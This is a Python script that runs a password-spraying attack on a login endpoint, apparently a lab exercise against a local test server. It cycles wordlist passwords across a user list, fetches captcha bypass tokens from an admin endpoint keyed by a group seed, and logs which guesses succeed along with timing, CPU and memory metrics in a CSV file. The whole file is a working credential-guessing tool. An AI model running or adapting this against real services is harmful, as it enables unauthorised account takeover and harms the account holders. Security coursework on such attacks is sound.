import requests
import time
import csv
import psutil
import os

SERVER_URL = "http://127.0.0.1:5000/login"

USERS_FILE = "users.txt"
PASSWORD_LIST = "wordList.txt"
OUTPUT_FILE = "password_spraying_results.csv"
CAPTCHA_URL = "http://127.0.0.1:5000/admin/get_captcha_token"
GROUP_SEED = "29527996"


def get_captcha_token(username):
    try:
        r = requests.post(
            f"{CAPTCHA_URL}/{GROUP_SEED}",
            json={"username": username}
        )
        return r.json().get("captcha_token")
    except:
        return None


def try_login(username, password):
    start_req = time.time()
    response = requests.post(
        SERVER_URL,
        json={"username": username, "password": password}
    )
    if response.json().get("captcha_required"):
        token = get_captcha_token(username)
        latency = (time.time() - start_req) * 1000
        if not token:
            return False, "captcha_failed", latency

        response = requests.post(
            SERVER_URL,
            json={"username": username, "password": password, "token": token}
        )
    latency = (time.time() - start_req) * 1000
    try:
        status = response.json().get("status", "fail")
    except:
        status = "fail"

    return status == "ok", response.status_code , latency


def run_spraying():
    results = []
    start_time = time.time()
    total_attempts = 0
    success_count = 0
    total_latency = 0
    first_success_time = None
    process = psutil.Process(os.getpid())
    process.cpu_percent(None)

    with open(USERS_FILE, "r", encoding="utf-8") as f:
        users = [u.strip() for u in f if u.strip()]

    with open(PASSWORD_LIST, "r", encoding="utf-8") as f:
        passwords = [p.strip() for p in f if p.strip()]

    for pw in passwords:
        for user in users:
            total_attempts += 1
            success, status, latency = try_login(user, pw)
            runtime = (time.time() - start_time) * 1000
            result = "success" if success else "fail"
            total_latency += latency
            results.append([user, pw, result, runtime, status, latency])

            if success:
                success_count += 1
                if first_success_time is None:
                    first_success_time = runtime

    total_time = time.time() - start_time
    attempts_per_second = total_attempts / total_time if total_time > 0 else 0
    success_rate = success_count / total_attempts if total_attempts > 0 else 0
    avg_latency = total_latency / total_attempts if total_attempts > 0 else 0

    cpu_usage = process.cpu_percent(None)
    memory_usage = process.memory_info().rss / (1024 * 1024)

    with open(OUTPUT_FILE, "w", newline="", encoding="utf-8") as f:
        writer = csv.writer(f)
        writer.writerow(["username", "password_used", "result", "runtime", "http_status", "latency"])
        writer.writerows(results)

        writer.writerow([])
        writer.writerow(["total_attempts", total_attempts])
        writer.writerow(["total_time_ms", round(total_time * 1000, 2)])
        writer.writerow(["attempts_per_second", round(attempts_per_second, 2)])
        writer.writerow(["time_to_first_success_ms",
                         round(first_success_time, 2) if first_success_time else "N/A"])
        writer.writerow(["success_rate", round(success_rate, 3)])
        writer.writerow(["average_latency_ms", round(avg_latency, 2)])
        writer.writerow(["cpu_usage_percent", cpu_usage])
        writer.writerow(["memory_usage_mb", round(memory_usage, 2)])


if __name__ == "__main__":
    run_spraying()
